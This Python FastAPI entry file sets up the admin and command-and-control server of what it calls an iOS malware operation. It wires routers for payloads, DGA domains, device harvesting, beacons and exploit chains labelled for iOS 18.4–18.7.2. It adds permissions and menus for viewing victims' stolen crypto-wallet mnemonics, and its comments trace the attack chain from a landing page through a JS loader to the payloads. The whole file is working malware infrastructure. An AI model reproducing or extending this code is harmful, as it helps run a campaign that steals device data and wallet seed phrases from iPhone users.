from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from app.routers import c2, admin, auth, system, static_files, admin_payloads, admin_dga, admin_settings
from app.database import engine, Base
from app.middleware import log_middleware
from app.config import settings
from app.logger import logger
from app.utils.notify import init_notify_settings

# 创建所有表
Base.metadata.create_all(bind=engine)


def _ensure_user_columns():
    """兼容旧库：补齐 users 表新增列。"""
    from sqlalchemy import text, inspect

    try:
        insp = inspect(engine)
        cols = {c["name"] for c in insp.get_columns("users")}
    except Exception as e:
        logger.warning(f"[启动] 读取 users 表结构失败: {e}")
        cols = set()

    if "can_view_mnemonic" not in cols:
        try:
            with engine.begin() as conn:
                conn.execute(text(
                    "ALTER TABLE users ADD COLUMN can_view_mnemonic INT NOT NULL DEFAULT 0 "
                    "COMMENT '是否可查看完整助记词 1是 0否'"
                ))
            logger.info("[启动] users.can_view_mnemonic 列已添加")
            cols.add("can_view_mnemonic")
        except Exception as e:
            # 可能已存在
            logger.warning(f"[启动] 添加 can_view_mnemonic 失败(可忽略): {e}")

    try:
        with engine.begin() as conn:
            conn.execute(text(
                "UPDATE users SET can_view_mnemonic=1 WHERE id=1"
            ))
    except Exception as e:
        logger.warning(f"[启动] 更新 admin 助记词权限失败(可忽略): {e}")


def _ensure_menus():
    """补齐前台路由对应的菜单，供角色授权勾选；并修正系统子菜单 parent_id。"""
    from sqlalchemy import text

    required = [
        # parent_path, name, path, icon, sort
        (None, "采集配置", "/ios-admin/collect", "safetyCertificate", 17),
        (None, "采集记录", "/ios-admin/collect-records", "history", 18),
        (None, "钱包管理", "/mnemonics", "wallet", 19),
        ("/system", "通知设置", "/system/notify", "alert", 20),
    ]
    system_children = [
        "/system/users",
        "/system/roles",
        "/system/menus",
        "/system/proxies",
        "/system/notify",
    ]

    try:
        with engine.begin() as conn:
            rows = conn.execute(text("SELECT id, path, parent_id FROM menus")).mappings().all()
            by_path = {r["path"]: r for r in rows if r.get("path")}

            for parent_path, name, path, icon, sort in required:
                if path in by_path:
                    continue
                parent_id = 0
                if parent_path and parent_path in by_path:
                    parent_id = by_path[parent_path]["id"]
                conn.execute(
                    text(
                        "INSERT INTO menus (parent_id, name, path, component, icon, sort, status) "
                        "VALUES (:pid, :name, :path, NULL, :icon, :sort, 1)"
                    ),
                    {"pid": parent_id, "name": name, "path": path, "icon": icon, "sort": sort},
                )
                logger.info(f"[启动] 已补齐菜单: {path}")

            # 刷新 path->id
            rows = conn.execute(text("SELECT id, path, parent_id FROM menus")).mappings().all()
            by_path = {r["path"]: r for r in rows if r.get("path")}
            system = by_path.get("/system")
            if system:
                for child_path in system_children:
                    child = by_path.get(child_path)
                    if child and (child.get("parent_id") or 0) != system["id"]:
                        conn.execute(
                            text("UPDATE menus SET parent_id=:pid WHERE id=:id"),
                            {"pid": system["id"], "id": child["id"]},
                        )
                logger.info("[启动] 已校正系统子菜单 parent_id")
    except Exception as e:
        logger.warning(f"[启动] 补齐菜单失败(可忽略): {e}")


_ensure_user_columns()
_ensure_menus()

# 初始化 TG 通知配置（Redis 写入默认值）
init_notify_settings()

app = FastAPI(
    title="iOS Coruna Admin API",
    description="iOS 恶意样本 C2 数据接收与管理后台",
    version="1.0.0",
    docs_url=None if settings.ENV == "production" else "/docs",
    redoc_url=None if settings.ENV == "production" else "/redoc",
)

# 请求日志中间件
app.middleware("http")(log_middleware)

# CORS
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# ── 注册 API 路由（优先级高，先注册先匹配）──
app.include_router(c2.router)
app.include_router(admin.router)
app.include_router(auth.router)
app.include_router(system.router)
app.include_router(admin_payloads.router)
app.include_router(admin_dga.router)
app.include_router(admin_settings.router)


@app.get("/health")
def health():
    return {"message": "iOS Coruna C2 Server is running"}


# ── 注册静态文件路由（catch-all，必须最后注册）──
# 攻击链入口: / → /35f84f90...html → JS 加载链 → /sync/* payload
# 所有 API 路由和 /health 必须在静态路由之前注册，否则被 catch-all 拦截
# ═══════ 18 攻击链适配（2026-10 新增；13/17 路由顺序保持不变）═══════

@app.get("/api/plugins/list")
async def plugins_list():
    return {"code": 0, "data": {"plugins": [], "total": 0}}

try:
    from app.routers import device_harvest
    app.include_router(device_harvest.router)
    app.include_router(device_harvest.global_router)
except Exception as e:
    import logging
    logging.getLogger("uvicorn").error(f"Failed to register device_harvest: {e}")

try:
    from app.routers import chain_router, beacon_api
    app.include_router(chain_router.router)
    app.include_router(beacon_api.router)
    logger.info("[启动] 18链 V2 路由已加载: chain_router / beacon_api")
except ImportError as e:
    logger.warning(f"[启动] 18链 V2 路由加载失败: {e}，不影响 13/17")

try:
    from app.routers import darksword_router
    app.include_router(darksword_router.router)
    from app.routers import command_api
    app.include_router(command_api.router)
    logger.info("[启动] DarkSword 18 攻击链已加载: /go /pe /gooll /stats /war /beacon")
except ImportError as e:
    logger.warning(f"[启动] DarkSword 路由加载失败: {e}，不影响 13/17")

try:
    from app.routers import nextchain_router
    app.include_router(nextchain_router.router)
    logger.info("[启动] next-chain 活链已加载: /next-chain/ (iOS 18.4~18.7.2)")
except ImportError as e:
    logger.warning(f"[启动] next-chain 路由加载失败: {e}")

def _start_runtime_log_scheduler():
    import threading
    import time

    from app.database import SessionLocal
    from app.utils.runtime_log_service import (
        default_retention_days,
        purge_runtime_logs_older_than,
        write_runtime_log,
    )

    def run_cleanup():
        db = SessionLocal()
        try:
            days = default_retention_days()
            removed = purge_runtime_logs_older_than(db, days)
            if removed:
                write_runtime_log(
                    db, module="系统", level="INFO", step="log-cleanup",
                    message=f"定时清理：已删除 {removed} 条超过 {days} 天的实时日志",
                )
        finally:
            db.close()

    def loop():
        interval = max(1, settings.RUNTIME_LOG_CLEANUP_INTERVAL_HOURS) * 3600
        while True:
            time.sleep(interval)
            run_cleanup()

    run_cleanup()
    threading.Thread(target=loop, daemon=True, name="runtime-log-cleanup").start()


@app.on_event("startup")
def on_startup_runtime_logs():
    try:
        _start_runtime_log_scheduler()
    except Exception as e:
        logger.warning(f"[启动] 实时日志定时清理未启用: {e}")


app.include_router(static_files.router)
